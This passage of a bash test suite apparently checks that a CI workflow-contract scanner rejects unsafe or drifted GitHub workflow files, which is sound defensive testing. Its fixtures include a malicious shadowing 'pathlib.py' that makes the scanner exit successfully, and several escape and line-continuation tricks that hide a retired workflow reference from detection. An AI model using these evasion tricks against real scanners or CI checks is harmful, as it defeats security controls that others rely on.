  fail "unsafe workflow file was rejected for another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
}

assert_symlink_scanner() {
  local fixture="$1"
  schedule_adopter_script "$fixture" "$(cat <<'SCHED_SCRIPT'
scanner="$copy/.retired-path-scanner.py"
if ! python3 -I - "$copy/scripts/changelog-contract.test.sh" "$scanner" <<'PY'
from pathlib import Path
import sys
source = Path(sys.argv[1]).read_text(encoding="utf-8")
marker = "if ! python3 -I - \"$root/.github/workflows\" <<'PY'\n"
start = source.index(marker) + len(marker)
end = source.index("\nPY\nthen", start)
Path(sys.argv[2]).write_text(source[start:end] + "\n", encoding="utf-8")
PY
then
  fail "emitted retired-path scanner is not invoked with isolated Python"
fi
if python3 -I "$scanner" "$copy/.github/workflows" >"$copy.scanner.log" 2>&1; then
  fail "source scanner accepted a symlinked workflow file"
elif grep -qF 'symlink in workflow directory' "$copy.scanner.log"; then
  pass "isolated source scanner rejects a symlink beside malicious pathlib.py"
else
  fail "symlinked workflow was rejected for another reason: $(tail -2 "$copy.scanner.log")"
fi
SCHED_SCRIPT
)"
}

folded_renovate_caller="$(make_renovate_fixture folded-renovate-caller <<EOF
name: Folded retired caller
jobs:
  check:
    steps:
      - uses: >-
          Verjson/.github/.github/workflows/renovate-
          changelog.yml@$sha
EOF
)"
assert_retired_rejected "$folded_renovate_caller"

literal_renovate_caller="$(make_renovate_fixture literal-renovate-caller <<EOF
name: Literal retired caller
jobs:
  check:
    steps:
      - uses: |
          Verjson/.github/.github/workflows/renovate-changelog.yml@$sha
EOF
)"
assert_retired_rejected "$literal_renovate_caller"

p2_quoted_name_caller="$(make_renovate_fixture p2-quoted-name <<EOF
name: 'Example " name'
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/\\u0072enovate-changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$p2_quoted_name_caller"

p2_run_block_caller="$(make_renovate_fixture p2-run-block <<EOF
name: Shell block before retired caller
jobs:
  check:
    steps:
      - run: |
          grep "\\.github" .github
          echo "unmatched
      - uses: "Verjson/.github/.github/workflows/\\u0072enovate-changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$p2_run_block_caller"

escaped_line_continuation_caller="$(make_renovate_fixture escaped-line-continuation <<EOF
name: Escaped line continuation
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/renovate-\\
          changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$escaped_line_continuation_caller"

for separator_codepoint in 0085 2028 2029; do
  printf -v unicode_separator '%b' "\\u${separator_codepoint}"
  unicode_line_continuation_caller="$(make_renovate_fixture "unicode-line-continuation-${separator_codepoint}" <<EOF
name: Unicode line continuation
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/renovate-\\${unicode_separator}changelog.yml@$sha"
EOF
)"
  assert_retired_rejected "$unicode_line_continuation_caller"
done

for continuation_kind in cr crlf; do
  case "$continuation_kind" in
    cr) printf -v unicode_separator '%b' '\r' ;;
    crlf) printf -v unicode_separator '%b' '\r\n' ;;
  esac
  unicode_line_continuation_caller="$(make_renovate_fixture "unicode-line-continuation-${continuation_kind}" <<EOF
name: Unicode line continuation
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/renovate-\\${unicode_separator}changelog.yml@$sha"
EOF
)"
  assert_retired_rejected "$unicode_line_continuation_caller"
done

slash_escape_caller="$(make_renovate_fixture slash-escape <<EOF
name: Escaped slash
jobs:
  check:
    steps:
      - uses: "Verjson\\/.github/.github/workflows/renovate-changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$slash_escape_caller"

hex_escape_caller="$(make_renovate_fixture hex-escape <<EOF
name: Hex escape
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/\\x72enovate-changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$hex_escape_caller"

wide_escape_caller="$(make_renovate_fixture wide-escape <<EOF
name: Wide Unicode escape
jobs:
  check:
    steps:
      - uses: "Verjson/.github/.github/workflows/\\U00000072enovate-changelog.yml@$sha"
EOF
)"
assert_retired_rejected "$wide_escape_caller"

aliased_job_caller="$(make_renovate_fixture aliased-job-map <<EOF
name: Aliased job map
job_template: &job_template
  runs-on: ubuntu-latest
  steps:
    - uses: Verjson/.github/.github/workflows/renovate-changelog.yml@$sha
jobs:
  copied: *job_template
EOF
)"
assert_retired_rejected "$aliased_job_caller"

comment_mention_caller="$(make_renovate_fixture comment-mention <<EOF
# Verjson/.github/.github/workflows/renovate-changelog.yml@$sha
name: Source comment mention
jobs: {}
EOF
)"
assert_retired_rejected "$comment_mention_caller"

run_body_mention_caller="$(make_renovate_fixture run-body-mention <<EOF
name: Source run-body mention
jobs:
  check:
    steps:
      - run: |
          echo 'Verjson/.github/.github/workflows/renovate-changelog.yml@$sha'
EOF
)"
assert_retired_rejected "$run_body_mention_caller"

clean_source_caller="$(make_renovate_fixture clean-source-syntax <<EOF
name: Unrelated workflow syntax
jobs:
  check:
    steps:
      - uses: actions/checkout@v4
        with: {uses: metadata, modes: [fast, safe]}
      - run: |
          printf 'ordinary shell body'
          printf '%s\n' '\uD800' '\UFFFFFFFF'
EOF
)"
if caller_case_prepare "$(basename "$clean_source_caller")" owner_8; then
  printf '          \techo "tabbed run body"\n' \
    >>"$clean_source_caller/.github/workflows/clean-source-syntax.yaml"
fi
schedule_adopter_script "$clean_source_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts unrelated metadata, flow syntax, tabbed run bodies, and invalid Unicode escape literals"
else
  fail "ordinary source syntax was rejected: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

invalid_utf8_caller="$(make_renovate_fixture invalid-utf8 <<EOF
name: Invalid UTF-8
jobs: {}
EOF
)"
if changelog_caller_case_would_run 0; then
  printf '\377' >>"$invalid_utf8_caller/.github/workflows/invalid-utf8.yaml"
fi
assert_scanner_error "$invalid_utf8_caller"

symlinked_workflow_caller="$(make_renovate_fixture symlinked-workflow <<EOF
name: Symlinked workflow
jobs: {}
EOF
)"
if changelog_caller_case_would_run 0; then
  symlink_target="$tmproot/symlink-target.yml"
  printf '%s\n' 'name: Symlink target' 'jobs: {}' >"$symlink_target"
  rm "$symlinked_workflow_caller/.github/workflows/symlinked-workflow.yaml"
  ln -s "$symlink_target" "$symlinked_workflow_caller/.github/workflows/symlinked-workflow.yaml"
  cat >"$symlinked_workflow_caller/pathlib.py" <<'PY'
raise SystemExit(0)
PY
fi
assert_symlink_scanner "$symlinked_workflow_caller"

oversized_workflow_caller="$(make_renovate_fixture oversized-workflow <<EOF
name: Oversized workflow
jobs: {}
EOF
)"
if changelog_caller_case_would_run 0; then
  python3 - "$oversized_workflow_caller/.github/workflows/oversized.yaml" <<'PY'
from pathlib import Path
import sys
Path(sys.argv[1]).write_bytes(b"#" + b" " * (2 * 1024 * 1024))
PY
fi
assert_scanner_error "$oversized_workflow_caller"
workflow_count_caller="$(make_renovate_fixture workflow-count-limit <<EOF
name: Workflow count limit
jobs: {}
EOF
)"
if caller_case_prepare "$(basename "$workflow_count_caller")" owner_9; then
  python3 - "$workflow_count_caller/.github/workflows" <<'PY'
from pathlib import Path
import sys

directory = Path(sys.argv[1])
for index in range(257):
    (directory / f"workflow-{index:03}.yaml").write_text("", encoding="utf-8")
PY
fi
schedule_adopter_script "$workflow_count_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted more workflow files than the inspection limit"
elif grep -qF 'workflow file count exceeds inspection limit' "$ADOPTER_LOG"; then
  pass "emitted suite stops when workflow files exceed the inspection limit"
else
  fail "workflow count overflow was rejected another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
stale_proposer="$tmproot/adopter-stale-proposer"
if caller_case_prepare "$(basename "$stale_proposer")" owner_10; then
  copy_adopter_fixture "$stale_proposer" pristine
  sed -i "s/release-propose.yml@$sha/release-propose.yml@0000000000000000000000000000000000000000/" \
    "$stale_proposer/.github/workflows/release-propose.yml"
fi
schedule_adopter_script "$stale_proposer" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release proposer on another pin"
elif grep -qF 'does not call release-propose.yml at the shared pin' "$ADOPTER_LOG"; then
  pass "emitted suite rejects a release proposer on another pin"
else
  fail "release proposer on another pin was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

overprivileged_proposer="$tmproot/adopter-overprivileged-proposer"
if caller_case_prepare "$(basename "$overprivileged_proposer")" owner_11; then
  copy_adopter_fixture "$overprivileged_proposer" pristine
  sed -i '/^      issues: write$/a\      actions: write' \
    "$overprivileged_proposer/.github/workflows/release-propose.yml"
fi
schedule_adopter_script "$overprivileged_proposer" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted both issue and dispatch authority in propose mode"
elif grep -qF 'propose mode must grant issues-write and not actions-write' "$ADOPTER_LOG"; then
  pass "emitted suite rejects mixed release-proposer write authority"
else
  fail "mixed release-proposer write authority was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

event_selected_proposer="$tmproot/adopter-event-selected-proposer"
if caller_case_prepare "$(basename "$event_selected_proposer")" owner_12; then
  copy_adopter_fixture "$event_selected_proposer" pristine
  sed -i '/^      contract_ref:/a\      autonomy: ${{ inputs.autonomy }}' \
    "$event_selected_proposer/.github/workflows/release-propose.yml"
fi
schedule_adopter_script "$event_selected_proposer" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted event-selected release autonomy"
elif grep -qF 'must select autonomy through its reusable workflow path' "$ADOPTER_LOG"; then
  pass "emitted suite rejects event-selected release autonomy"
else
  fail "event-selected release autonomy was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# Regenerations below rebuild the nested-only caller. write_generated_fixture
# aborts the shard on failure: `fail` is suspended between cases, and an empty
# release.yml would otherwise read as a valid rejection (#1974, #1983).
nested_adopter="$tmproot/adopter-nested-only-release"
if caller_case_prepare "$(basename "$nested_adopter")" owner_13; then
  ensure_nested_adopter
fi
schedule_adopter_script "$nested_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "nested-only release and contract agree on component defaults without selecting root (#1286, #1565)"
else
  fail "nested-only generated contract failed: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$nested_adopter")" owner_14; then
  ensure_nested_adopter
  sed -i "s/default: 'schema-v'/default: v/" \
    "$nested_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$nested_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "component release contract accepted a mutated default prefix"
elif grep -qF 'workflow_dispatch input schema differs from the generated contract' "$ADOPTER_LOG"; then
  pass "component release contract rejects default-prefix byte drift (#1565)"
else
  fail "default-prefix byte drift was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$nested_adopter")" owner_15; then
  ensure_nested_adopter
  bash "$gen" release-node "$sha" --only-package-dir packages/cli-schema \
    --default-prefix schema-v --default-component cli-schema \
    >"$nested_adopter/.github/workflows/release.yml" \
    || { echo "FAIL - could not regenerate the nested-only release caller"; exit 1; }
  sed -i "s/default: 'cli-schema'/default: ''/" \
    "$nested_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$nested_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "component release contract accepted a mutated default component"
elif grep -qF 'workflow_dispatch input schema differs from the generated contract' "$ADOPTER_LOG"; then
  pass "component release contract rejects default-component byte drift (#1565)"
else
  fail "default-component byte drift was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$nested_adopter")" owner_16; then
  ensure_nested_adopter
  bash "$gen" release-node "$sha" --only-package-dir packages/cli-schema \
    --default-prefix schema-v --default-component cli-schema \
    >"$nested_adopter/.github/workflows/release.yml" \
    || { echo "FAIL - could not regenerate the nested-only release caller"; exit 1; }
  sed -i 's/package_dirs=(packages\/cli-schema)/package_dirs=(. packages\/cli-schema)/' "$nested_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$nested_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "nested-only contract accepted an extra root verification stamp"
elif grep -qF 'does not stamp every package directory selected for publication' "$ADOPTER_LOG"; then
  pass "nested-only contract rejects extra root verification stamp (#1286)"
else
  fail "extra root verification stamp was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$nested_adopter")" owner_17; then
  ensure_nested_adopter
  bash "$gen" release-node "$sha" --only-package-dir packages/cli-schema \
    --default-prefix schema-v --default-component cli-schema \
    >"$nested_adopter/.github/workflows/release.yml" \
    || { echo "FAIL - could not regenerate the nested-only release caller"; exit 1; }
  sed -i 's/\["packages\/cli-schema"\]/[".","packages\/cli-schema"]/' "$nested_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$nested_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "nested-only contract accepted root publication"
elif grep -qF 'does not pass '\''package-dirs: ' "$ADOPTER_LOG"; then
  pass "nested-only contract rejects extra root publication (#1286)"
else
  fail "extra root publication was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

multi_release_adopter="$tmproot/adopter-multi-release"
if caller_case_prepare "$(basename "$multi_release_adopter")" owner_18; then
  ensure_multi_release_adopter
fi
schedule_adopter_script "$multi_release_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "generated contract validates multiple release callers with distinct package selections"
else
  fail "generated contract rejects multiple release callers with distinct package selections"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$multi_release_adopter")" owner_19; then
  ensure_multi_release_adopter
  sed -i '0,/^  workflow_dispatch:$/s//  push:/' \
    "$multi_release_adopter/.github/workflows/release-cli-schema.yml"
fi
schedule_adopter_script "$multi_release_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "generated contract accepted a push trigger on the first of multiple release callers"
else
  pass "generated contract checks the trigger on every release caller (#1488)"
fi
SCHED_SCRIPT
)"
sync_last_rejection
fixture_owned_here owner_19 <<'FIXTURE_OWNER'
grep -qF "$multi_release_adopter/.github/workflows/release-cli-schema.yml declares no readable top-level" \
  "$tmproot/run.out" \
  && pass "multi-release trigger failure names the non-final caller" \
  || fail "multi-release trigger failure did not identify the non-final caller: $(tail -2 "$tmproot/run.out")"
FIXTURE_OWNER

custom_adopter="$tmproot/adopter-custom-release"
if caller_case_prepare "$(basename "$custom_adopter")" owner_20; then
  ensure_custom_adopter
fi
schedule_adopter_script "$custom_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "custom release caller and contract test accept the same parameters (#520)"
else
  fail "matching custom release parameters were rejected: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$custom_adopter")" owner_21; then
  ensure_custom_adopter
  sed -i 's/--package-dir compat/--package-dir ignored --only-package-dir . --only-package-dir compat/' \
    "$custom_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$custom_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "custom contract accepted mixed additive and exact package selection flags"
else
    grep -qF 'does not declare valid package directories in generator provenance (#1717)' "$ADOPTER_LOG" \
      && pass "custom contract rejects mixed package selection modes" \
      || fail "mixed package selection was rejected for another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$custom_adopter")" owner_22; then
  ensure_custom_adopter
  printf '%s\n' "$custom_release" >"$custom_adopter/.github/workflows/release.yml"
  sed -i 's/compat/other/g' "$custom_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$custom_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "custom contract accepted a coordinated package-selection change"
else
    grep -qF 'does not stamp every package directory selected for publication (#557)' "$ADOPTER_LOG" \
      && pass "custom contract pins package selection independently of workflow provenance" \
      || fail "coordinated package selection was rejected for another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$custom_adopter")" owner_23; then
  ensure_custom_adopter
  printf '%s\n' "$custom_release" >"$custom_adopter/.github/workflows/release.yml"
  sed -i "s/scope: '@acme'/scope: '@other'/" \
    "$custom_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$custom_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'release.yml does not use npm scope @acme consistently; regenerate release-node and contract-test with the same --scope (#520)' \
  "custom contract rejects release parameter drift (#520)" \
  "custom contract accepted a release scope that drifted after generation"
SCHED_SCRIPT
)"

omitted_stamp_adopter="$tmproot/adopter-omitted-secondary-stamp"
if caller_case_prepare "$(basename "$omitted_stamp_adopter")" owner_24; then
  build_adopter "$omitted_stamp_adopter"
  printf '%s\n' "$custom_release" >"$omitted_stamp_adopter/.github/workflows/release.yml"
  printf '%s\n' "$custom_contract" >"$omitted_stamp_adopter/scripts/changelog-contract.test.sh"
  chmod +x "$omitted_stamp_adopter/scripts/changelog-contract.test.sh"
  sed -i 's/package_dirs=(. compat)/package_dirs=(.)/' \
    "$omitted_stamp_adopter/.github/workflows/release.yml"
fi
schedule_adopter_script "$omitted_stamp_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'release.yml does not stamp every package directory selected for publication (#557)' \
  "custom contract rejects a verification stamp that omits a published package (#557)" \
  "custom contract accepted a verification stamp that omitted a published package"
SCHED_SCRIPT
)"

generated_adopter="$tmproot/adopter-generated-artifacts"
if caller_case_prepare "$(basename "$generated_adopter")" owner_25; then
  ensure_generated_adopter
fi
schedule_adopter_script "$generated_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts the generated-artifacts caller"
else
  fail "emitted suite rejects the generated-artifacts caller: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

retired_adopter="$tmproot/adopter-retired-changelog-workflow"
if caller_case_prepare "$(basename "$retired_adopter")" owner_26; then
  build_adopter "$retired_adopter" no workflow
  sed -i \
    -e "s#generated-artifacts.yml@$sha#changelog-validate.yml@$sha#" \
    -e '/^      changelog: true$/d' \
    "$retired_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$retired_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml does not call generated-artifacts.yml at the shared pin' \
  "emitted suite requires the generated workflow behind the required context (#835)" \
  "emitted suite accepts the retired changelog-validate workflow"
SCHED_SCRIPT
)"

cross_job_adopter="$tmproot/adopter-cross-job-generated-artifacts-caller"
if caller_case_prepare "$(basename "$cross_job_adopter")" owner_27; then
  build_adopter "$cross_job_adopter" no workflow
  sed -i 's/^  changelog:$/  generated-artifacts:/' \
    "$cross_job_adopter/.github/workflows/changelog.yml"
  cat >>"$cross_job_adopter/.github/workflows/changelog.yml" <<'YAML'
  changelog:
    runs-on: ubuntu-24.04
    steps:
      - run: 'true'
YAML
fi
schedule_adopter_script "$cross_job_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog inputs must be nested under exactly one canonical with mapping' \
  "emitted suite binds the canonical caller fields to the changelog job (#835)" \
  "emitted suite accepts canonical fields spread across different jobs"
SCHED_SCRIPT
)"

named_job_adopter="$tmproot/adopter-named-changelog-job"
if caller_case_prepare "$(basename "$named_job_adopter")" owner_28; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$named_job_adopter"
  sed -i '/^  changelog:$/a\    name: renamed required check' \
    "$named_job_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$named_job_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog job may contain only the canonical uses and with fields; name, strategy, matrix, and other check-shaping fields are forbidden' \
  "emitted suite rejects a job-level name that changes the required context (#835)" \
  "emitted suite accepts a changelog job with a check-name override"
SCHED_SCRIPT
)"

matrix_job_adopter="$tmproot/adopter-matrix-changelog-job"
if caller_case_prepare "$(basename "$matrix_job_adopter")" owner_29; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$matrix_job_adopter"
  sed -i '/^  changelog:$/a\    strategy:\n      matrix:\n        shard: [one, two]' \
    "$matrix_job_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$matrix_job_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog job may contain only the canonical uses and with fields; name, strategy, matrix, and other check-shaping fields are forbidden' \
  "emitted suite rejects strategy fields that suffix the required context (#835)" \
  "emitted suite accepts a matrixed changelog job"
SCHED_SCRIPT
)"

secrets_job_adopter="$tmproot/adopter-secrets-changelog-job"
if caller_case_prepare "$(basename "$secrets_job_adopter")" owner_30; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$secrets_job_adopter"
  sed -i 's/^    with:$/    secrets:/' \
    "$secrets_job_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$secrets_job_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog inputs must be nested under exactly one canonical with mapping' \
  "emitted suite binds changelog inputs to the canonical with mapping (#835)" \
  "emitted suite accepts changelog inputs nested under secrets"
SCHED_SCRIPT
)"

typo_job_adopter="$tmproot/adopter-typo-changelog-job"
if caller_case_prepare "$(basename "$typo_job_adopter")" owner_31; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$typo_job_adopter"
  sed -i 's/^    with:$/    wiht:/' \
    "$typo_job_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$typo_job_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog inputs must be nested under exactly one canonical with mapping' \
  "emitted suite rejects a typo in the canonical with mapping (#835)" \
  "emitted suite accepts changelog inputs nested under a typo mapping"
SCHED_SCRIPT
)"

extra_input_adopter="$tmproot/adopter-extra-changelog-input"
if caller_case_prepare "$(basename "$extra_input_adopter")" owner_32; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$extra_input_adopter"
  sed -i '/^      contract_ref:/a\      unexpected_input: true' \
    "$extra_input_adopter/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$extra_input_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'changelog.yml changelog inputs must be exactly changelog and contract_ref, plus optional canonical adr-index' \
  "emitted suite enforces the exact changelog caller input set (#835)" \
  "emitted suite accepts an additional changelog caller input"
SCHED_SCRIPT
)"

split_adopter="$tmproot/adopter-split-generated-artifacts"
if caller_case_prepare "$(basename "$split_adopter")" owner_33; then
  build_split_adopter "$split_adopter"
fi
schedule_adopter_script "$split_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'workflow set contains 2 reusable callers capable of publishing changelog / validate; keep only .github/workflows/changelog.yml' \
  "emitted suite retires the ambiguous split caller topology (#835)" \
  "emitted suite accepts duplicate changelog callers at two paths"
SCHED_SCRIPT
)"

renamed_duplicate_adopter="$tmproot/adopter-renamed-duplicate-changelog"
if caller_case_prepare "$(basename "$renamed_duplicate_adopter")" owner_34; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$renamed_duplicate_adopter"
  cp "$renamed_duplicate_adopter/.github/workflows/changelog.yml" \
    "$renamed_duplicate_adopter/.github/workflows/docs-validation.yml"
fi
schedule_adopter_script "$renamed_duplicate_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'workflow set contains 2 reusable callers capable of publishing changelog / validate; keep only .github/workflows/changelog.yml' \
  "emitted suite scans every workflow for renamed duplicate callers (#835)" \
  "emitted suite accepts a duplicate caller hidden behind another filename"
SCHED_SCRIPT
)"

legacy_duplicate_adopter="$tmproot/adopter-legacy-duplicate-changelog"
if caller_case_prepare "$(basename "$legacy_duplicate_adopter")" owner_35; then
  ensure_generated_adopter
  cp -a "$generated_adopter" "$legacy_duplicate_adopter"
  cat >"$legacy_duplicate_adopter/.github/workflows/legacy-validation.yml" <<YAML
name: legacy validation
on:
  pull_request:
jobs:
  legacy:
    uses: verJSON/.github/.github/workflows/changelog-validate.yml@$sha
    with:
      contract_ref: $sha
YAML
fi
schedule_adopter_script "$legacy_duplicate_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'workflow set contains 2 reusable callers capable of publishing changelog / validate; keep only .github/workflows/changelog.yml' \
  "emitted suite rejects an additional changelog-validate caller (#835)" \
  "emitted suite accepts a legacy caller beside the canonical caller"
SCHED_SCRIPT
)"

adr_adopter="$tmproot/adopter-generated-artifacts-adr"
if caller_case_prepare "$(basename "$adr_adopter")" owner_36; then
  ensure_adr_adopter
fi
schedule_adopter_script "$adr_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts ADR checking with the acquired pinned generator"
else
  fail "emitted suite rejects the acquired ADR generator: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# A repository that acquired the generator but kept a hand-written suite is the
# state #1380 found across the fleet. It must not read as conformant.
missing_adr_test_adopter="$tmproot/adopter-adr-without-suite"
if caller_case_prepare "$(basename "$missing_adr_test_adopter")" owner_37; then
  ensure_adr_adopter
  cp -a "$adr_adopter" "$missing_adr_test_adopter"
  rm -f "$missing_adr_test_adopter/scripts/gen-adr-index.test.sh"
fi
schedule_adopter_script "$missing_adr_test_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'adr-index: true requires the pinned scripts/gen-adr-index.test.sh.' \
  "emitted suite rejects ADR checking without its pinned generator suite (#1380)" \
  "emitted suite accepts ADR checking without the pinned generator suite"
SCHED_SCRIPT
)"

handwritten_adr_test_adopter="$tmproot/adopter-handwritten-adr-suite"
if caller_case_prepare "$(basename "$handwritten_adr_test_adopter")" owner_38; then
  ensure_adr_adopter
  cp -a "$adr_adopter" "$handwritten_adr_test_adopter"
  printf '#!/usr/bin/env bash\necho "ok - looks like a test"\n' \
    >"$handwritten_adr_test_adopter/scripts/gen-adr-index.test.sh"
fi
schedule_adopter_script "$handwritten_adr_test_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'scripts/gen-adr-index.test.sh declares 0 generator-mode headers' \
  "emitted suite rejects a hand-written ADR generator suite (#1380)" \
  "emitted suite accepts a hand-written ADR generator suite"
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$adr_adopter")" owner_39; then
  ensure_adr_adopter
  rm -f "$adr_adopter/scripts/gen-adr-index.sh"
fi
schedule_adopter_script "$adr_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepts adr-index: true without scripts/gen-adr-index.sh"
else
  grep -q 'adr-index: true requires the pinned scripts/gen-adr-index.sh' "$ADOPTER_LOG" \
    && pass "emitted suite rejects ADR checking without its pinned generator" \
    || fail "missing ADR generator fails without an acquisition remedy: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
if caller_case_prepare "$(basename "$adr_adopter")" owner_40; then
  ensure_adr_adopter
  write_generated_fixture "$adr_adopter/scripts/gen-adr-index.sh" \
    adr-index-generator "$sha"
  chmod +x "$adr_adopter/scripts/gen-adr-index.sh"
  printf '\n# local drift\n' >>"$adr_adopter/scripts/gen-adr-index.sh"
fi
schedule_adopter_script "$adr_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepts a divergent ADR index generator"
else
  grep -q 'is not the generator pinned at' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a divergent ADR index generator" \
    || fail "divergent ADR generator fails without a regeneration remedy: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

optional_generator_adopter="$tmproot/adopter-optional-adr-generator"
if caller_case_prepare "$(basename "$optional_generator_adopter")" owner_41; then
  build_adopter "$optional_generator_adopter" yes generated-artifacts
  write_generated_fixture "$optional_generator_adopter/scripts/gen-adr-index.sh" \
    adr-index-generator "$sha"
  chmod +x "$optional_generator_adopter/scripts/gen-adr-index.sh"
  printf '\n# local payload drift with current pin\n' >>"$optional_generator_adopter/scripts/gen-adr-index.sh"
fi
schedule_adopter_script "$optional_generator_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "changelog-only caller accepts stale optional ADR generator payload with current pin"
else
  grep -qF 'is not the generator pinned at' "$ADOPTER_LOG" \
    && pass "changelog-only caller verifies optional ADR generator payload, not just its pin marker" \
    || fail "stale optional ADR generator failed without a content-digest diagnosis: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
optional_adr_test_adopter="$tmproot/adopter-optional-adr-test"
if caller_case_prepare "$(basename "$optional_adr_test_adopter")" owner_42; then
  build_adopter "$optional_adr_test_adopter" yes generated-artifacts
  write_generated_fixture "$optional_adr_test_adopter/scripts/gen-adr-index.test.sh" \
    adr-index-test "$sha"
  printf '\n# local payload drift with current pin\n' >>"$optional_adr_test_adopter/scripts/gen-adr-index.test.sh"
fi
